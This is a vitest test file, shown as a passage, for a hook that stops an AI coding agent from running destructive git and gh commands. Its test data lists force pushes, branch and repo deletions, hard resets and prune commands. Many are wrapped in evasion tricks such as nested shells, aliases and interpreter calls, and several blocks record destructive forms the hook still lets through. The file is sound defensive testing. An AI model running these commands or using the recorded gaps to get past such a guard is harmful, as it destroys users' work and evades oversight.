// Guard rails for NEXORA-OP-1 §3: the PreToolUse hook (scripts/hooks/guard-git.mjs) and the
// check:policy rule that keeps the deny rules and the hook registered in .claude/settings.json.
// Most cases run the hook's decision in this process (tests/guard-hook.ts); the cases that test the hook
// process itself (output protocol, worker, watchdog, time limits, environment) spawn it.
import { spawnSync } from "node:child_process";
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterAll, afterEach, beforeAll, describe, expect, it } from "vitest";
import { HOOK, ROOT, decideInProcess, escalations, fastDecision, removeRepos, repoOn, spawnHook, withHardLimit } from "./guard-hook.js";

const POLICY_SCRIPT = join(ROOT, "scripts/check-policy.mjs");

afterAll(() => removeRepos());

/** The hook's decision for `command` in a repository on `branch` (made in this process); deny reason or null. */
function hookDecision(command: string, branch = "claude/feature"): string | null {
  return decideInProcess(command, repoOn(branch));
}

/** Like hookDecision(), but spawns the hook process (end to end: stdin JSON in, deny JSON out). */
function spawnedDecision(command: string, branch = "claude/feature"): string | null {
  return spawnHook(command, repoOn(branch));
}

describe("guard-git PreToolUse hook", () => {
  it.each([
    "git push origin :feature-x",
    "git push -d origin feature-x",
    "git push --delete origin feature-x",
    "git push origin --delete feature-x",
    "git push --force origin x",
    "git push --force-with-lease origin x",
    "git push -fu origin x",
    "git -C . push --force origin x",
    "git -c core.x=y push -f origin x",
    "git push origin +HEAD:x",
    "git push --mirror origin",
    "git push origin main",
    "git push origin main --no-verify",
    "git push origin HEAD:main",
    "git push origin HEAD:refs/heads/main",
    "git push origin refs/heads/main",
    "git reset --hard",
    "git reset HEAD~1 --hard",
    "git -c x=y reset --hard",
    "git clean -xdf",
    "git clean -fd",
    "git branch -D old",
    "git branch --delete --force old",
    "git filter-repo --path secret",
    "git filter-branch --tree-filter x",
    "gh pr merge 1 --squash",
    "gh api -X PUT repos/o/r/pulls/1/merge",
    "gh repo delete o/r --yes",
    "cd /tmp && git push origin main",
    "npm test; git push --force origin x",
  ])("denies %s", (command) => {
    expect(spawnedDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "git push -u origin claude/blissful-goldberg-keaxoi",
    "git push origin claude/fix-main",
    "git push -u origin feature-flags",
    "git push -u origin claude/x 2>&1 | tail -3",
    "git fetch origin main",
    "git diff main...HEAD",
    "git log origin/main",
    "git merge --no-edit FETCH_HEAD",
    "git reset --soft HEAD~1",
    "git clean -n",
    "git branch -d merged-branch",
    "gh api repos/o/r/pulls/1",
    "gh api repos/o/r/pulls/1/merge",
    'echo "git push --force"',
    "npm run verify",
    // The gated merge command (NEXORA-OP-1 §2.5) is the only merge path.
    "npm run merge-pr -- 1",
    "npm run merge-pr -- 1 --dry-run",
    "npm run merge-pr -- 1 --head abc1234 --method squash",
  ])("allows %s", (command) => {
    expect(spawnedDecision(command)).toBeNull();
  });

  it.each(["gh pr merge 1 --squash", "gh api -X PUT repos/o/r/pulls/1/merge", "gh api repos/o/r/merges -f base=main -f head=claude/x"])(
    "points a raw merge (%s) to the gated command",
    (command) => {
      expect(spawnedDecision(command)).toMatch(/npm run merge-pr -- <n>.*§2\.5/);
    },
  );

  it("denies a push that names no refspec while main is checked out, and allows it on a feature branch", () => {
    expect(spawnedDecision("git push", "main")).toMatch(/main is checked out/);
    expect(spawnedDecision("git push -u origin HEAD", "main")).toMatch(/main is checked out/);
    expect(spawnedDecision("git push")).toBeNull();
    expect(spawnedDecision("git push -u origin HEAD")).toBeNull();
  });

  it("gives no opinion on unreadable input", () => {
    const result = spawnSync(process.execPath, [HOOK], { input: "not json", encoding: "utf8" });
    expect(result.status).toBe(0);
    expect(result.stdout).toBe("");
  });
});

describe("guard-git: destructive local git operations (NX-AUD-006)", () => {
  const denied: [string, RegExp][] = [
    ["git checkout -f", /git checkout --force/],
    ["git checkout -qf claude/x", /git checkout --force/],
    ["git checkout --force claude/x", /git checkout --force/],
    ["git -C . checkout --forc claude/x", /git checkout --force/],
    ["git checkout .", /git checkout of the whole directory/],
    ["git checkout -- .", /git checkout of the whole directory/],
    ["git checkout HEAD -- .", /git checkout of the whole directory/],
    ["git checkout HEAD~1 ./", /git checkout of the whole directory/],
    ["git checkout -- :/", /git checkout of the whole directory/],
    // other pathspecs git (or the shell, for an unquoted *) reads as the whole tree
    ...[":", "'*'", "*", "./*", "'../*'", ".//", "://", "':/*'", ":/*", "':(top)'", "':(top)*'"].flatMap((p): [string, RegExp][] => [
      [`git checkout -- ${p}`, /git checkout of the whole directory/],
      [`git restore ${p}`, /git restore of the whole directory/],
    ]),
    ["git restore .", /git restore of the whole directory/],
    ["git restore -- .", /git restore of the whole directory/],
    ["git restore --source=HEAD~1 .", /git restore of the whole directory/],
    ["git restore --staged --worktree .", /git restore of the whole directory/],
    ["git restore -SW .", /git restore of the whole directory/],
    ["git restore ../", /git restore of the whole directory/],
    ["git switch -f claude/x", /git switch --force/],
    ["git switch --force claude/x", /git switch --force/],
    ["git switch --discard-changes claude/x", /git switch --force/],
    ["git switch --disc claude/x", /git switch --force/],
    ["git stash drop", /git stash drop/],
    ["git stash drop -q stash@{1}", /git stash drop/],
    ["git stash clear", /git stash clear/],
    ["git branch -M new-name", /overwrites a branch/],
    ["git branch -m --force old new", /overwrites a branch/],
    ["git branch -mf old new", /overwrites a branch/],
    ["git branch -f claude/x HEAD~1", /overwrites a branch/],
    ["git branch --force claude/x HEAD~1", /overwrites a branch/],
    ["git branch -C old new", /overwrites a branch/],
    ["git reflog expire --expire=now --all", /git reflog expire/],
    ["git gc --prune=now", /git gc --prune=now/],
    ["git gc --aggressive --prune=all", /git gc --prune=now/],
    ["git gc --pru=now", /git gc --prune=now/],
    ["git gc --prune=0", /git gc --prune=now/],
    ["git gc --prune=0.seconds.ago", /git gc --prune=now/],
    ["git gc --prune='0 days'", /git gc --prune=now/],
    ["git -c gc.pruneExpire=now gc", /git gc --prune=now/],
    ["git -c gc.pruneExpire=now gc --prune", /git gc --prune=now/],
    ['git -c "gc.pruneExpire=$D" gc', /git gc --prune=now/],
    ["GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=gc.pruneExpire GIT_CONFIG_VALUE_0=now git gc", /git gc --prune=now/],
    ["git config gc.pruneExpire now", /setting gc\.pruneExpire to now/],
    ["git config --global gc.pruneexpire now", /setting gc\.pruneExpire to now/],
    ['git config gc.pruneExpire "$AGE"', /setting gc\.pruneExpire to now \(or a value known only at run time\)/],
    ['git config gc.reflogExpire "$AGE"', /setting gc\.reflogExpire to now \(or a value known only at run time\)/],
    // the reflog expiry gc runs, whatever --prune says
    ["git -c gc.reflogExpire=now -c gc.reflogExpireUnreachable=now gc", /git gc with gc\.reflogExpire=now/],
    ["git -c gc.reflogExpireUnreachable=0 gc --no-prune", /git gc with gc\.reflogExpire=now/],
    ["git -c gc.refs/heads/x.reflogExpire=all gc --prune=2.weeks.ago", /git gc with gc\.reflogExpire=now/],
    ['git -c "gc.reflogExpire=$D" gc', /git gc with gc\.reflogExpire=now/],
    ["GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=gc.reflogExpire GIT_CONFIG_VALUE_0=now git gc", /git gc with gc\.reflogExpire=now/],
    ["git config gc.reflogExpire now", /setting gc\.reflogExpire to now/],
    ["git config set gc.reflogExpireUnreachable now", /setting gc\.reflogExpire to now/],
    ["git config --global gc.reflogExpire 0", /setting gc\.reflogExpire to now/],
    // the word after --sort is its value, the one after that is an option again
    ["git branch --sort -refname -f claude/x HEAD~1", /overwrites a branch/],
    ["git branch --sort=refname -f claude/x HEAD~1", /overwrites a branch/],
    // here --sort is the value of --format
    ["git branch --format --sort -f claude/x HEAD~1", /overwrites a branch/],
    // the same operations nested, after another command or with arguments from xargs
    ["npm test; git stash clear", /git stash clear/],
    ["bash -c 'git checkout -- .'", /git checkout of the whole directory/],
    ["echo claude/x | xargs git checkout -f", /git checkout --force/],
    // through the wrappers the hook parses, and a subprocess call whose string is a command
    ["env A=b git restore .", /git restore of the whole directory/],
    ["sudo -u ci git -C /repo stash drop", /git stash drop/],
    ["timeout 5 nice git branch -M x", /overwrites a branch/],
    ["(cd src && git checkout .)", /git checkout of the whole directory/],
    ["G=git; $G reflog expire --all", /git reflog expire/],
    ["P=.; git checkout -- $P", /git checkout of the whole directory/],
    ["find . -name '*.ts' -exec git checkout -f {} +", /git checkout --force/],
    ["git-checkout .", /git checkout of the whole directory/],
    ["git -c alias.co=checkout co .", /git checkout of the whole directory/],
    ["git -c alias.co='!git restore' co .", /git restore of the whole directory/],
    ["git config alias.wipe 'stash clear'", /git stash clear/],
    ["git submodule foreach 'git checkout -- .'", /git checkout of the whole directory/],
    [`node -e "require('child_process').execSync('git checkout -- * ', { cwd: '.' })"`, /git checkout of the whole directory/],
    [`python3 - <<'EOF'\nimport subprocess\nsubprocess.run("cd x && git restore .", shell=True, cwd="src")\nEOF`, /git restore of the whole directory/],
    [`perl -e 'system("git switch -f x")'`, /git switch --force/],
    [`php -r 'passthru("git checkout -- .");'`, /git checkout of the whole directory/],
    [`awk 'BEGIN { system("git stash drop") }'`, /git stash drop/],
    [`node -e "require('child_process').execFileSync('bash', ['-c', 'git checkout -- .'])"`, /git checkout of the whole directory/],
    ["ruby -e 'puts `git stash clear`'", /git stash clear/],
    ["perl -e 's/a/b/; my $x = `git restore .`;'", /git restore of the whole directory/],
    // a name s or m opens no pattern
    ["ruby -e 'items.each { |s| `git stash drop` }'", /git stash drop/],
    ["ruby -e 'items.each { |k, s| `git stash drop` }'", /git stash drop/],
    ["ruby -e 'Dir.glob(\"a\").each do |m| `git stash drop` end'", /git stash drop/],
    ["perl -e 'my ($s, $t) = (1, `git stash drop`);'", /git stash drop/],
    [`node -e "const cp = require('child_process'); cp.exec('git stash drop')"`, /git stash drop/],
    [`node -e "require('child_process').spawnSync('/bin/bash', ['-o', 'pipefail', '-c', 'git stash drop'])"`, /git stash drop/],
    [`python3 -c "import subprocess; subprocess.run(['su', 'ci', '-c', 'git stash drop'])"`, /git stash drop/],
    // --help and -h as an option's value, and --get as one, ask for nothing
    ["git branch --format --help -f claude/x HEAD~1", /overwrites a branch/],
    ["git branch --forma --help -f claude/x HEAD~1", /overwrites a branch/],
    ["git branch --with --help -f claude/x HEAD~1", /overwrites a branch/],
    ["git branch --without --help -f claude/x HEAD~1", /overwrites a branch/],
    ["git restore --source --help .", /git restore of the whole directory/],
    ["git switch -f --create --help", /git switch --force/],
    ["git reflog expire --expire --help --all", /git reflog expire/],
    ["git gc --prune=now --max-cruft-size --help", /git gc --prune=now/],
    ["git checkout -f -- --help", /git checkout --force/],
    ["git config --comment --get gc.pruneExpire now", /setting gc\.pruneExpire to now/],
  ];
  it.each(denied)("denies %s", (command, reason) => {
    expect(hookDecision(command)).toMatch(reason);
  });

  const allowed = [
    "git restore --staged src/x.ts",
    "git restore --staged .",
    "git restore -S .",
    "git restore src/x.ts",
    "git restore -sfeature src/x.ts",
    "git restore .github/workflows/x.yml",
    "git restore src/*",
    "git restore '*.ts'",
    "git restore *.ts",
    "git restore ./src/*",
    "git restore ':/src/*'",
    "git restore ':(top)src/x.ts'",
    "git restore --staged '*'",
    "git checkout -- 'src/*'",
    "git checkout -- *.ts",
    "git checkout -- src/x.ts",
    "git checkout -- -f",
    "git checkout HEAD -- ../x.ts",
    "git checkout claude/x",
    "git checkout -b new",
    "git checkout -bfix",
    "git checkout -b $B",
    "git checkout -B claude/x",
    "git checkout -p .",
    "git switch claude/x",
    "git switch -c new",
    "git switch -cfix",
    "git switch -C claude/x",
    "git branch new",
    "git branch -m new-name",
    "git branch -uorigin/feature",
    "git branch --format='%(refname)'",
    "git branch --sort -refname",
    "git branch --sort -refname:lstrip=2",
    "git branch -a --sort -v:refname",
    "git branch --list --sort -refname 'claude/*'",
    // -C in the command that feeds xargs is that command's own option
    "git -C . branch --merged | xargs git branch -d",
    "git -C /repo branch --merged main | grep -v main | xargs git -C /repo branch -d",
    "git -C /repo for-each-ref --format='%(refname:short)' refs/heads/claude | xargs -n1 git branch -d",
    "git branch --merged | grep -C1 claude | xargs git branch -d",
    "git stash",
    "git stash push -m drop",
    "git stash pop",
    "git stash apply",
    "git stash list",
    "git gc",
    "git gc --auto",
    "git gc --prune=2.weeks.ago",
    "git gc --prune=0.5.weeks.ago",
    "git gc --prune=01/01/2020",
    "git gc --prune=never",
    "git gc --no-prune",
    "git -c gc.pruneExpire=2.weeks.ago gc",
    "git -c gc.pruneExpire=now gc --prune=2.weeks.ago",
    "git -c gc.pruneExpire=now gc --no-prune",
    "git config gc.pruneExpire 2.weeks.ago",
    "git config --get gc.pruneExpire",
    "git -c gc.reflogExpire=90.days gc",
    "git -c gc.reflogExpire=never gc",
    "git -c gc.reflogExpire=now status",
    "git config gc.reflogExpire 90.days",
    "git config --get gc.reflogExpire",
    "git config --unset gc.reflogExpire",
    // a key known only at run time stays allowed (a recorded limitation)
    'git -c "$X" gc',
    // as does the whole tree named as a directory (another one)
    "git checkout -- /repo",
    "git restore src/..",
    // and a pattern that a shell may expand to `.` and `..` (quoted, git matches only names that start so)
    "git checkout -- .*",
    "git restore ..*",
    "git restore '..*'",
    "git reflog",
    "git reflog show expire",
    "git reflog expire --dry-run --all",
    'git commit -m "docs: never run git checkout -- . or git stash drop"',
    // help and pure reads (and removing a key)
    ...["stash drop --help", "stash drop -h", "stash clear -h", "checkout --help", "checkout -f --help", "restore . -h", "switch -f --help"],
    ...["branch -M --help", "reflog expire --help", "reflog expire --all -h", "gc --prune=now --help", "config --help gc.pruneExpire now"],
    // also after a long option without a value, and as the (invalid) name after -b
    ...["checkout -f --quiet -h", "restore . --quiet --help", "reflog expire --stale-fix --help", "gc --prune=now --aggressive --help"],
    ...["branch -M --quiet --help", "switch --force --help", "checkout -f --merge --help", "checkout -b --help"],
    ...["config --show-origin --get gc.reflogExpire now", "config --get-all gc.pruneExpire now", "config --list", "config --unset gc.pruneExpire now"],
  ].map((c) => (/^(?:git|GIT_)/.test(c) ? c : `git ${c}`));
  it.each(allowed)("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // The destructive forms GUARD-RAILS.md records as not denied ("Destructive local git operations the hook does not
  // deny"). Pinned so that the document stays true: a change of the hook that denies one has to update the list too.
  it.each([
    // further pathspecs of the whole tree, or of nearly all of it
    "git checkout -- :.",
    "git restore ':(glob)**'",
    "git restore '?*'",
    "git checkout -- ':!README.md'",
    // paths, options and subcommands known only at run time
    "git checkout -- $P",
    "echo . | xargs git checkout --",
    "git restore --pathspec-from-file=list.txt",
    "git checkout $F",
    "git switch $F",
    "git restore $F",
    "git stash $A",
    "git reflog $A",
    "git gc $A",
    "echo -f | xargs git checkout",
    "echo drop | xargs git stash",
    "git gc --prune=$D",
    // -p with its answers piped in
    "yes | git checkout -p .",
    "yes | git restore -p",
    // other commands that overwrite uncommitted work or delete objects and reflog entries
    "git read-tree --reset -u HEAD",
    "git checkout-index -f -a",
    "git rm -rf .",
    "git reset --merge",
    "git gc --prune=1.second.ago",
    "git maintenance run",
    "git -c gc.pruneExpire=now maintenance run",
    "git prune",
    "git reflog delete HEAD@{1}",
    // -C read as an option of the command that feeds xargs
    "echo -C old new | xargs git branch",
  ])("leaves a recorded limitation allowed: %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Words the hook only guesses to be a git command (interpreter code, script arguments, text that does not parse)
  // are not judged by these rules: a word of another key, string, call, sentence or argument is not git's.
  const otherWords = [
    `node -e "require('child_process').execFileSync('git', ['checkout', '-b', 'claude/x'], { cwd: '.' })"`,
    `node -e "require('child_process').spawnSync('git', ['checkout', '--', 'src/x.ts'], { cwd: '..', stdio: 'inherit' })"`,
    `node -e "const { execSync } = require('child_process'); ok ? execSync('git checkout a') : execSync('git checkout b')"`,
    `python3 -c "import subprocess; subprocess.run(['git', 'restore', '--', 'src/x.ts'], cwd='.', check=True)"`,
    `python3 - <<'EOF'\nimport subprocess\nsubprocess.run(["git", "checkout", "claude/x"], cwd=".")\nEOF`,
    `python3 - <<'EOF'\nimport pathlib\np = pathlib.Path("a.md")\np.write_text(p.read_text().replace("Use git restore file : it is safe", "x"))\nEOF`,
    `ruby -e 'system("git", "checkout", "claude/x", chdir: ".")'`,
    // a product in the same statement is no pathspec either
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'checkout', 'claude/x'], capture_output=True, text=True).stderr, '-' * 20)\nEOF`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'restore', 'a.ts']).returncode, 2 ** 3)\nEOF`,
    `node -e "const cp = require('child_process'); const ok = cp.execSync('git checkout x').length > 0 ? 1 * 2 : 3"`,
    `node tools/note.mjs "Use git restore file : it is safe"`,
    `python3 - <<'EOF'\nimport json\nprint(json.dumps({"cmd": "git checkout claude/x", "ok": True}))\nEOF`,
    `python3 - <<'EOF'\nimport subprocess\nsubprocess.run(['git', 'checkout', 'claude/x'], env={'GIT_PAGER': 'cat'})\nEOF`,
    `node -e "require('child_process').execSync('git checkout claude/x', {'encoding': 'utf8'})"`,
    `node tools/note.mjs '{"cmd":"git checkout claude/x","why":"test"}'`,
    `python3 - <<'EOF'\nimport json\njson.dump({"step": "git restore src/a.ts", "why": "undo"}, open("out.json", "w"))\nEOF`,
    `python3 - <<'EOF'\nimport os\nrows = [{"form": "git checkout -b new", "decision": "allow"}]\nEOF`,
    `python3 - <<'EOF'\nimport subprocess\nprint(subprocess.run(['git', 'checkout', 'claude/x'], capture_output=True).stdout[:])\nEOF`,
    `python3 -c "import subprocess as s; print(s.run(['git','branch','--show-current'],capture_output=True), s.run(['git','-C','/repo','status'],capture_output=True))"`,
    `node -e "const {execSync}=require('child_process'); console.log(execSync('git branch').toString(), execSync('git -C /repo status').toString())"`,
    `python3 -c "import subprocess as s; print(s.run(['git','-C','/a','branch'],capture_output=True), s.run(['git','-C','/b','branch'],capture_output=True))"`,
    "node tools/note.mjs 'git branch --show-current' 'git -C /repo status'",
    `node -e "const cp=require('child_process'); console.log(cp.execSync('git branch').toString(), cp.execSync('grep -f p x').toString())"`,
    "python3 tools/r.py --step 'git restore src/a.ts' --root .",
    "python3 tools/r.py --cmd 'git checkout x' --out .",
    "node tools/run.mjs 'git checkout x' -f",
    "node tools/note.mjs 'git switch x' 'rm -f y'",
    `node -e "const {execSync}=require('child_process'); execSync('git checkout x'), execSync('rm -f y')"`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'restore', 'a.ts']).stderr or '.')\nEOF`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'checkout', 'x'], capture_output=True, text=True).stdout.split('.'))\nEOF`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'stash']), 'drop')\nEOF`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'reflog']), 'expire')\nEOF`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'gc']), '--prune=now')\nEOF`,
    `python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'config', 'gc.pruneExpire']), 'now')\nEOF`,
    "node tools/run.mjs 'git stash' drop",
    `node tools/run.mjs '{"args":["git","checkout","x"],"cwd":".","flags":["-f"]}'`,
    `node tools/run.mjs "{'cmd': 'git checkout x', 'root': '.'}"`,
    "python3 tools/r.py git checkout x --root .",
    "python3 -c 'import json; print(json.dumps(\"{\\\"cmd\\\": \\\"git checkout x\\\", \\\"root\\\": \\\".\\\"}\"))'",
    `node -e "const cp=require('child_process'); const s=cp.execSync('git checkout x').toString().replace(/'/g, '.')"`,
    `python3 - <<'EOF'\nimport os\nos.system("git restore ':(top)src/x.ts'")\nEOF`,
    `python3 - <<'EOF'\nimport os\nos.system("git restore 'src/[ab]*'")\nEOF`,
    `node tools/note.mjs "usage: git checkout [-f] <branch>"`,
    `node tools/note.mjs "run git branch, then git -C /repo status"`,
    `node -e "const {run}=require('./x'); run({cmd: 'git', args: ['checkout', 'x'], cwd: '.'})"`,
    "case $x in a) echo $(git checkout x) . ;; esac; case",
    `ruby -e 'system("git", "checkout", "x", chdir: "."); puts "."'`,
    `perl -e 'system("git", "checkout", "x") and die "."'`,
    "node tools/run.mjs git checkout x --root .",
    "python3 tools/r.py git restore src/a.ts -o .",
    `case $x in a) python3 -c 'import os; run(["git", "checkout", "x"], cwd=".")' ;; esac`,
    `case $x in a) echo "on git checkout x" . ;; esac`,
    "python3 -c 'import subprocess # don'\\''t\ntool.go(\"cd x && git checkout -- src/a.ts\", shell=True, cwd=\".\")  # it'\\''s'",
    // prose, comments, a run-time command name
    "node scripts/task.mjs --body 'Run git checkout main, then docker build -t app . and test'",
    `node scripts/task.mjs '{"title":"Docs","body":"Run git checkout main, then docker build -t app . and test"}'`,
    `python3 - <<'E'\nfrom pathlib import Path\np = Path("README.md")\np.write_text(p.read_text() + "After git checkout, run \`npx eslint .\` and \`npm test\`.\\n")\nE`,
    `node - <<'E'\nconst fs = require("fs");\nfs.appendFileSync("README.md", "Run git switch main, then docker build -f Dockerfile and test.\\n");\nE`,
    `python3 - <<'PY'\nimport os\ntext = "Run git branch, then rm -f x"\nPY`,
    `python3 - <<'E'\nimport subprocess\n# subprocess.run("git checkout main", shell=True, cwd=".")\nsubprocess.run("git status", shell=True, cwd=".")\nE`,
    `python3 - <<'E'\nimport subprocess\nsubprocess.run("git checkout main", shell=True, cwd=".")\nsubprocess.run("git status", shell=True, cwd=".")\nE`,
    `node -e "\nconst { execSync } = require('child_process');\n// execSync('git checkout main', '.')\nexecSync('git status');\n"`,
    `python3 - <<'PY'\nimport subprocess\nsubprocess.run(["git", "status"])  # git checkout x would need cwd "."\nPY`,
    `node - <<'JS'\nconst cp = require('child_process');\nrun('git checkout x');\n${"`${".repeat(2000)}\nJS`,
    `case $x in a) ${Array.from({ length: 300 }, (_, n) => `git checkout x${n} ;`).join(" ")} ;; esac; case`,
    `python3 - <<'EOF'\nimport subprocess\nsubprocess.run(["git", "commit", "-m", "Run git checkout main, then docker build -t app ."])\nEOF`,
    '"$DOTNET" restore .',
    // calls that run no command, a -c that is no shell's, and backticks in a pattern
    `python3 - <<'EOF'\nimport re\nprint(len(re.compile(r"git stash drop").findall(open("a.md").read())))\nEOF`,
    `node -e "const fs = require('fs'); const re = /drop/; console.log(re.exec('git stash drop').index)"`,
    `node -e "const cp = require('child_process'); console.log(/drop/i.exec('git stash drop').index)"`,
    `python3 -c "import subprocess; subprocess.run(['bash', 'x.sh']); subprocess.run(['grep', '-c', 'git stash drop', 'a.md'])"`,
    "perl -pi -e 's/`git stash drop`/`git stash pop`/g' a.md",
    "perl -pi -e 's{Use `git checkout .` here}{x}' a.md",
    "ruby -pi -e 'gsub(/`git stash drop`/, \"x\")' a.md",
  ];
  it.each(otherWords)("allows a harmless git command next to other words: %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Known limitations (GUARD-RAILS.md): the same guess would be right here, and the forms stay allowed.
  it.each([
    "node tools/run.mjs git checkout -- .",
    "node tools/run.mjs 'git stash drop'",
    `node tools/run.mjs '{"cmd":"git restore .","why":"test"}'`,
    `node -e "require('child_process').execFileSync('git', ['checkout', '--', '.'])"`,
    `python3 - <<'EOF'\nimport subprocess\nsubprocess.run(["git", "checkout", "-f"], check=True)\nEOF`,
    `python3 - <<'EOF'\nfrom invoke import Context\nContext().run("git restore .")\nEOF`,
    `python3 - <<'EOF'\nimport subprocess\n# don't keep local edits\nsubprocess.run('git restore .', shell=True)\nEOF`,
    `python3 -c 'import subprocess; subprocess.run(shell=True, args="git checkout .")'`,
    "ruby -e 'puts(s, `git stash drop`)'",
    "ruby -e 'h.each { |k, *s| `git stash drop` }'",
    "perl -e 'my $x = $o->m(1) . `git stash drop`;'",
    "ruby -e 'x = %x(git checkout .)'",
    "perl -pe 's/x/`git stash drop`/e' a.md",
    "case $x in a) git checkout . ;; esac; case",
    '"$GIT" checkout .',
  ])("leaves a destructive form in words it only guesses allowed: %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it("leaves the older rules reading every word of the statement", () => {
    expect(hookDecision("node tools/run.mjs 'git reset' --hard")).toMatch(/git reset --hard/);
    expect(hookDecision("node tools/run.mjs 'git branch' -D x")).toMatch(/force-deleting a branch/);
    expect(hookDecision(`python3 - <<'EOF'\nfrom subprocess import run\nprint(run(['git', 'clean']), '-f')\nEOF`)).toMatch(/git clean -f/);
  });

  // One form of each operation decided by the worker alone (the in-thread stage is off).
  it.each([
    "checkout -f",
    "checkout .",
    "checkout -- *",
    "restore .",
    "restore ':(top)'",
    "switch -f claude/x",
    "stash drop",
    "branch -M x",
    "reflog expire --all",
    "gc --prune=now",
    "gc --prune=0",
    "-c gc.pruneExpire=now gc",
    "config gc.pruneExpire now",
  ])("denies git %s in the worker with the in-thread stage's reason", (args) => {
    const cwd = repoOn("claude/feature");
    const reason = spawnHook(`git ${args}`, cwd, { ...process.env, NEXORA_GUARD_FAST_MS: "0" });
    expect(reason).toMatch(/^NEXORA-OP-1 §3: /);
    expect(reason).toBe(hookDecision(`git ${args}`));
  });

  it("allows single-file and unforced forms in the worker too", () => {
    const command = "git restore --staged . && git checkout -- src/x.ts && git stash pop && git branch -m new-name && git gc --auto && git reflog";
    expect(spawnHook(command, repoOn("claude/feature"), { ...process.env, NEXORA_GUARD_FAST_MS: "0" })).toBeNull();
  });
});

/** Creates an unborn repository at `dir` with `branch` checked out (no commits needed). */
function initRepo(dir: string, branch: string): void {
  spawnSync("git", ["init", "-q", dir]);
  spawnSync("git", ["-C", dir, "symbolic-ref", "HEAD", `refs/heads/${branch}`]);
}

/** The hook's decision with `cwd` as the session directory (made in this process); deny reason or null. */
function decide(command: string, cwd: string): string | null {
  return decideInProcess(command, cwd);
}

describe("guard-git: git commands inside substitutions and nested shells (GF-0020)", () => {
  it.each([
    'echo "$(git push --force origin x)"',
    "echo $(git push --force origin x)",
    "echo `git push --force origin x`",
    'echo "`git push -f origin x`"',
    "cat <(git push --force origin x)",
    "tee >(git push --force origin x) </dev/null",
    "diff <(git log) <(git reset --hard)",
    'echo "${UNSET:-$(git push --force origin x)}"',
    "echo $(( $(git push --force origin x) + 1 ))",
    "x=$(git branch -D old)",
    "git log > $(git clean -fd)",
    "bash -c 'git push --force origin x'",
    'sh -c "git push -f origin x"',
    "zsh -c 'git push --delete origin x'",
    "bash -lc 'cd /tmp && git push origin main'",
    "bash -e -o pipefail -c 'git reset --hard'",
    "busybox sh -c 'git push --force origin x'",
    "eval 'git push --force origin x'",
    'eval git push "--force" origin x',
    "sh -c 'bash -c \"eval git push --force origin x\"'",
    'bash -c "echo \\$(git push --force origin x)"',
    "echo x | xargs git push --force origin",
    "git branch --merged | xargs git branch -D",
    "printf '%s\\n' a b | xargs -n 1 git push origin",
    "find . -name x -exec git reset --hard \\;",
    "bash <<'EOF'\ngit push --force origin x\nEOF",
    "bash <<< 'git push --force origin x'",
    "echo 'git push --force origin x' | bash",
    "cat <<EOF\n$(git push --force origin x)\nEOF",
    "(git push --force origin x)",
    "{ git push --force origin x; }",
    "if true; then git push --force origin x; fi",
    "f() { git push --force origin x; }; f",
    "X=--force; git push $X origin x",
    'X="push --force"; git $X origin x',
    "git push origin {main,}",
    "git push origin ma''in",
    "git $SUB --force origin x",
    '"$GIT" push --force origin x',
    "node -e \"require('child_process').execSync('git push --force origin x')\"",
    "python3 -c \"import os; os.system('git reset --hard')\"",
    "bash -c 'git push --force origin \"x'",
    "git -c alias.p='push --force' p origin x",
    "git -c alias.p='!git push --force origin x' p",
    "git config alias.p 'push --force'",
    "watch -n 5 git push --force origin x",
  ])("denies %s", (command) => {
    const reason = hookDecision(command);
    expect(reason).toMatch(/^NEXORA-OP-1 §3: /);
    expect(reason).not.toMatch(/too deeply/);
  });

  it.each([
    'git commit -m "docs: never git push --force"',
    "echo 'git push --force origin x'",
    "echo '$(git push --force origin x)'",
    "git commit -m \"$(cat <<'EOF'\nfix: never run git push --force or git reset --hard\nEOF\n)\"",
    "cat <<'EOF'\ngit push --force origin x\nEOF",
    'grep -rn "git push --force" docs',
    'echo "$(git branch --show-current)"',
    "bash -c 'git status && git push -u origin claude/x'",
    "git branch --merged | xargs git branch -d",
    "bash scripts/build.sh",
    "echo x # git push --force",
    'gh pr create --title t --body "do not gh pr merge yet"',
    'git push -u origin "$(git branch --show-current)"',
    "for b in a b; do git push origin $b; done",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: option abbreviations, pattern refspecs and push configuration", () => {
  it.each([
    "git push --forc origin x",
    "git push --mirr origin",
    "git push --del origin x",
    "git reset --ha",
    "git push origin 'refs/heads/*'",
    "git push origin 'refs/heads/*:refs/heads/*'",
    "git -c push.default=matching push",
    "git -c remote.origin.push=refs/heads/main push",
    "git config remote.origin.push refs/heads/main:refs/heads/main",
    "git config --global alias.p '!git push origin main'",
    "gh alias set m 'pr merge'",
    "hub push --force origin x",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each(["git push --dry-run origin x", "git push --follow-tags origin x", "git config user.name x", "git config alias.st status"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: wrapper options before git (GF-0027)", () => {
  it.each([
    "env -i git push --force origin x",
    "env -u HOME git push -f origin x",
    "env --unset=HOME git push --force origin x",
    "env -i PATH=/usr/bin git push --force origin x",
    "env -C /tmp git push --force origin x",
    "env -S 'git push --force origin x'",
    "env -- git push --force origin x",
    "env - git reset --hard",
    "command -p git push --force origin x",
    "nice -n 10 git push --force origin x",
    "nice -5 git push --force origin x",
    "timeout 60 git push --force origin x",
